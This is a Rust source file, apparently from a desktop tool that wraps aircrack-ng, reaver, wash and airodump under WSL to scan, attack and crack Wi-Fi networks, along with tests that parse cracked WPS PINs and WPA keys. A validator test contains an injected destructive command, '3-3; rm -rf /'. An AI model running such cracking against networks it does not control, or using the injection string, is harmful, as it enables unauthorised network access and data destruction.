/// Crack WPA/WPA2 handshake con aircrack-ng dentro de la distro WSL (Kali-like).
/// Usa el pcap capturado por Linux; no instala paquetes. PMKID/22000 no aplica aquí.
#[command]
pub async fn linux_crack_aircrack(
    pcap_path: String,
    bssid: String,
    wordlist: Option<String>,
    seconds: Option<u64>,
) -> LinuxCrackResult {
    let secs = seconds.unwrap_or(300);
    tauri::async_runtime::spawn_blocking(move || {
        crack_aircrack_blocking(pcap_path, bssid, wordlist, secs)
    })
    .await
    .unwrap_or_else(|_| LinuxCrackResult {
        message: "join error".into(),
        engine: "aircrack-ng".into(),
        ..Default::default()
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn attach_script_marks_aic_by_id_not_busid() {
        // Un replug cambia el busid (medido 3-2 -> 3-4); el script debe seguir
        // tratando a la AIC como AIC y a la RT73 como RT73.
        let aic = attach_and_iface("a69c:8d83", "3-4");
        assert!(aic.contains("if [ '1' = '1' ]"));
        assert!(!aic.contains("'3-2'"));
        let rt = attach_and_iface("148f:2573", "3-3");
        assert!(rt.contains("if [ '0' = '1' ]"));
    }

    #[test]
    fn other_antenna_swaps_aic_and_rt73() {
        assert_eq!(other_antenna_id("a69c:8d83"), "148f:2573");
        assert_eq!(other_antenna_id("148f:2573"), "a69c:8d83");
    }

    #[test]
    fn choose_reaver_antenna_2g_rt73_5g_aic() {
        assert_eq!(choose_reaver_antenna(1), "148f:2573");
        assert_eq!(choose_reaver_antenna(14), "148f:2573");
        assert_eq!(choose_reaver_antenna(36), "a69c:8d83");
        assert_eq!(choose_reaver_antenna(149), "a69c:8d83");
    }

    #[test]
    fn iw_scan_parses_bss_signal_ssid_and_security() {
        let text = "\
BSS d8:a7:56:31:bf:13(on wlan0)
\tfreq: 2412
\tsignal: -58.00 dBm
\tcapability: ESS Privacy (0x0411)
\tRSN:
\t\t * Version: 1
\tSSID: La Fory 3H
BSS 44:d4:54:bc:de:f6(on wlan0)
\tfreq: 5180
\tsignal: -74.00 dBm
\tcapability: ESS (0x0401)
\tSSID: sagemcomDEF0
";
        let nets = parse_iw_scan(text);
        assert_eq!(nets.len(), 2);
        assert_eq!(nets[0].bssid, "d8:a7:56:31:bf:13");
        assert_eq!(nets[0].ssid, "La Fory 3H");
        assert_eq!(nets[0].channel, 1);
        assert_eq!(nets[0].signal, -58);
        assert_eq!(nets[0].security, "WPA2");
        assert_eq!(nets[1].channel, 36);
        assert_eq!(nets[1].security, "Abierta");
    }

    #[test]
    fn iw_scan_parses_wps_and_station_count() {
        let text = "\
BSS d8:a7:56:31:bf:13(on wlan0)
\tfreq: 2412.0
\tsignal: -68.00 dBm
\tSSID: La Fory 3H
\tWPS:	 * Version: 1.0
		 * Wi-Fi Protected Setup State: 2 (Configured)
		 * Response Type: 3 (AP)
		 * AP setup locked: 0x01
BSS 00:e0:20:14:89:39(on wlan0)
\tfreq: 2412.0
\tsignal: -80.00 dBm
\tSSID: MiFibra-2F3B_Ext
\tWPS:	 * Version: 1.0
		 * Wi-Fi Protected Setup State: 2 (Configured)
BSS 48:22:54:88:29:d6(on wlan0)
\tfreq: 2427.0
\tsignal: -46.00 dBm
\tSSID: TP-Link_29D6
\tBSS Load:
		 * station count: 4
";
        let nets = parse_iw_scan(text);
        assert_eq!(nets.len(), 3);
        assert!(nets[0].wps_known);
        assert_eq!(nets[0].wps_version, "1.0");
        assert!(nets[0].wps_locked);
        assert_eq!(nets[0].wps_state, Some(2));
        assert!(!nets[0].wps_seen);
        assert_eq!(nets[0].station_count, None);
        assert!(nets[1].wps_known);
        assert_eq!(nets[1].wps_version, "1.0");
        assert!(!nets[1].wps_locked);
        assert_eq!(nets[1].wps_state, Some(2));
        assert!(!nets[1].wps_seen);
        assert!(!nets[2].wps_known);
        assert!(nets[2].wps_seen);
        assert_eq!(nets[2].station_count, Some(4));
        assert_eq!(nets[2].signal, -46);
        assert_eq!(nets[2].channel, 4);
    }

    #[test]
    fn iw_scan_keeps_wps_and_security_after_bss_load_ie() {
        // Regresion: `BSS Load:` tambien empieza por "BSS " tras trim; antes
        // hacia flush y se perdian WPS/WPA/RSN del AP (0 con IE WPS en el
        // escaneo real de RT73 con BSS Load antes de WPS).
        let text = "\
BSS d8:a7:56:31:bf:13(on wlan0)
\tfreq: 2437.0
\tsignal: -62.00 dBm
\tSSID: La Fory 3H
\tBSS Load:
\t\t * station count: 2
\tWPS:\t * Version: 1.0
\t\t * Wi-Fi Protected Setup State: 2 (Configured)
\t\t * AP setup locked: 0x01
\tWPA:\t * Version: 1
\tRSN:\t * Version: 1
";
        let nets = parse_iw_scan(text);
        assert_eq!(nets.len(), 1);
        assert_eq!(nets[0].station_count, Some(2));
        assert!(nets[0].wps_known);
        assert_eq!(nets[0].wps_version, "1.0");
        assert!(nets[0].wps_locked);
        assert_eq!(nets[0].security, "WPA2");
        assert_eq!(nets[0].channel, 6);
    }

    #[test]
    fn wash_parses_rows_and_skips_header() {
        let text = "\
BSSID               Ch  dBm  WPS  Lck  Vendor    ESSID
--------------------------------------------------------------------------------
44:D4:54:BC:DE:F6    1  -74  2.0  No   Broadcom  sagemcomDEF0
D8:85:5E:4D:74:34    5  -76  2.0  Yes            DIGIFIBRA-C4zF
";
        let w = parse_wash(text);
        assert_eq!(w.len(), 2);
        assert_eq!(w[0].bssid, "44:d4:54:bc:de:f6");
        assert_eq!(w[0].essid, "sagemcomDEF0");
        assert_eq!(w[0].vendor, "Broadcom");
        assert!(!w[0].wps_locked);
        assert!(w[1].wps_locked);
        assert_eq!(w[1].essid, "DIGIFIBRA-C4zF");
    }

    #[test]
    fn wash_parses_json_lines() {
        let text = r#"{"bssid":"aa:bb:cc:dd:ee:ff","essid":"TestNet","channel":6,"rssi":-50,"wps_version":16,"wps_state":2,"wps_locked":1,"wps_manufacturer":"ACME","wps_model_name":"X1","wps_device_name":"Router","wps_config_methods":"0x2688","wps_selected_registrar":"0x1","wps_device_password_id":"0x0004","wps_rf_bands":"0x1"}"#;
        let w = parse_wash(text);
        assert_eq!(w.len(), 1);
        assert_eq!(w[0].bssid, "aa:bb:cc:dd:ee:ff");
        assert_eq!(w[0].essid, "TestNet");
        assert_eq!(w[0].channel, 6);
        assert_eq!(w[0].signal, -50);
        assert_eq!(w[0].wps_version, "1.0");
        assert!(w[0].wps_locked);
        assert_eq!(w[0].wps_state, Some(2));
        assert_eq!(w[0].wps_config_methods, Some(0x2688));
        assert_eq!(w[0].wps_password_id, Some(0x0004));
        assert!(w[0].wps_selected_registrar);
    }

    #[test]
    fn airodump_csv_parses_station_section_only() {
        let text = "\
BSSID, First time seen, Last time seen, channel, Speed, Privacy
AA:BB:CC:DD:EE:FF, 2026-12-23 10:00:00, 2026-12-23 10:01:00, 1, 54, WPA2

Station MAC, First time seen, Last time seen, Power, # packets, BSSID, Probed ESSIDs
DE:95:FB:BD:D8:44, 2026-12-23 10:00:00, 2026-12-23 10:01:00, -61, 120, 88:0F:A2:49:39:A4,
";
        let c = parse_airodump_csv(text);
        assert_eq!(c.len(), 1);
        assert_eq!(c[0].mac, "de:95:fb:bd:d8:44");
        assert_eq!(c[0].bssid, "88:0f:a2:49:39:a4");
        assert_eq!(c[0].frames, 120);
        assert_eq!(c[0].signal, -61);
    }

    #[test]
    fn reaver_output_parses_pin_and_psk() {
        let text = "\
[+] Trying pin \"12345670\"
[+] Pin cracked in 42 seconds
[+] WPS PIN: '12345670'
[+] WPA PSK: 'mi-clave-real'
[+] AP SSID: 'La Fory 3H'
";
        let (pin, psk) = parse_reaver_output(text);
        assert_eq!(pin.as_deref(), Some("12345670"));
        assert_eq!(psk.as_deref(), Some("mi-clave-real"));
        let (pin2, psk2) = parse_reaver_output("[!] WPS transaction failed (code: 0x02)");
        assert!(pin2.is_none() && psk2.is_none());
    }

    #[test]
    fn windows_path_translates_to_wsl() {
        assert_eq!(
            win_path_to_wsl("C:\\Users\\x\\AppData\\Local\\Temp\\uifipill_wps_cancel_1.flag"),
            "/mnt/c/Users/x/AppData/Local/Temp/uifipill_wps_cancel_1.flag"
        );
        assert_eq!(win_path_to_wsl("D:\\PROJECTS\\a\\b"), "/mnt/d/PROJECTS/a/b");
    }

    #[test]
    fn busid_validation_rejects_injection() {
        assert!(valid_busid("3-3"));
        assert!(valid_busid("1-2.4"));
        assert!(!valid_busid("3-3; rm -rf /"));
        assert!(!valid_busid(""));
    }
}

#[cfg(test)]
mod e2e_hardware {
    use super::*;

    const TARGET: &str = "d8:a7:56:31:bf:13";

    // E2E real del motor Linux (RT73/WSL2, red propia). No afirma PIN/PSK:
    // puede no haberlos. Log en C:\Users\Public\linux_e2e.log.
    #[tokio::test]
    #[ignore = "E2E hardware: RT73/WSL2 + red propia La Fory 3H"]
    async fn linux_clients_only() {
        let r = linux_clients_scan(0, Some(20)).await;
        println!("CLIENTS: {}\n  únicos: {}\n  salida:\n{}", r.message, r.clients.len(), r.output);
    }

    #[tokio::test]
    #[ignore = "E2E hardware: RT73/WSL2 + red propia La Fory 3H"]
    async fn linux_engine_e2e() {
        let mut log = String::new();

        // El status adjunta/detachea en una sola invocación; el scan/clientes/WPS/
        // reaver vuelven a adjuntar en su misma invocación (con retry).
        let status = linux_engine_status();
        log.push_str(&format!("STATUS: {}\n", status.message));
        assert!(
            status.ready && !status.interfaces.is_empty(),
            "status sin interfaz: {}",
            status.message
        );

        let nets = linux_scan_networks().await;
        log.push_str(&format!("SCAN: {}\n", nets.message));
        if !nets.success {
            log.push_str(&nets.output);
            let _ = std::fs::write(r"C:\Users\Public\linux_e2e.log", &log);
        }
        assert!(nets.success, "scan sin redes: {}", nets.message);
        let target = nets
            .networks
            .iter()
            .find(|n| n.bssid == TARGET)
            .or_else(|| nets.networks.iter().find(|n| n.bssid == "44:d4:54:bc:de:f6"));
        let Some(target) = target else {
            log.push_str("TARGET: no visible (BSSIDs:\n");
            for n in &nets.networks {
                log.push_str(&format!("  {} CH{} {} {}\n", n.bssid, n.channel, n.signal, n.ssid));
            }
            log.push_str(")\n");
let _ = std::fs::write(r"C:\Users\Public\linux_e2e.log", &log);
            panic!("objetivo no visible: {}", nets.message);
        };
        log.push_str(&format!(
            "TARGET: {} CH{} {} {}\n",
            target.bssid, target.channel, target.signal, target.ssid
        ));
        log.push_str(&format!(
            "NETS: {}\n",
            nets.networks
                .iter()
                .map(|n| format!("{} CH{} {} {}", n.bssid, n.channel, n.signal, n.ssid))
                .collect::<Vec<_>>()
                .join("\n")
        ));
        log.push_str(&nets.output);

        let clients = linux_clients_scan(target.channel, Some(20)).await;
        log.push_str(&format!("CLIENTS CH{}: {}\n", target.channel, clients.message));
        log.push_str(&format!("  clientes únicos: {}\n", clients.clients.len()));

        let wps = linux_wps_scan(Some(20)).await;
        log.push_str(&format!("WPS: {}\n", wps.message));
        log.push_str(&format!("  APs WPS: {}\n", wps.wps.len()));

        let reaver = linux_reaver(TARGET.to_string(), target.channel, None, Some(false), Some(90), None).await;
        log.push_str(&format!("REAVER: {}\n", reaver.message));
        log.push_str(&format!("  pin/psk presentes: {}/{}\n", reaver.pin.is_some(), reaver.psk.is_some()));
        log.push_str(&reaver.output);

        assert!(!wps.wps.is_empty(), "sin APs WPS en wash");
        assert!(
            reaver.output.contains("Associated with"),
            "reaver no asocio contra La Fory 3H"
        );

        let _ = std::fs::write(r"C:\Users\Public\linux_e2e.log", &log);
        println!("{log}");
    }
}

#[test]
#[ignore]
fn hw_linux_scan_networks() {
    let r = scan_networks_blocking();
    assert!(r.success, "scan falló: {}", r.message);
    assert!(!r.networks.is_empty(), "scan sin redes");
    println!("redes={}", r.networks.len());
}

#[cfg(test)]
mod aircrack_parse_tests {
    use super::parse_aircrack_key;

    #[test]
    fn parse_key_found_ignores_ansi_escapes() {
        // Salida real de aircrack-ng en WSL (ANSI aunque se redirija).
        let out = "\u{1b}[8;28H\u{1b}[2KKEY FOUND! [ 12345678 ]\u{1b}[11B\u{1b}[3;0H\nKEYFILE=12345678\n";
        assert_eq!(parse_aircrack_key(out).as_deref(), Some("12345678"));
    }

    #[test]
    fn parse_key_from_keyfile_line_only() {
        let out = "Failed to open file\nKEYFILE=MOM12345\n";
        assert_eq!(parse_aircrack_key(out).as_deref(), Some("MOM12345"));
    }

    #[test]
    fn parse_no_key_is_none() {
        let out = "Passphrase not in dictionary\n";
        assert_eq!(parse_aircrack_key(out), None);
    }
}
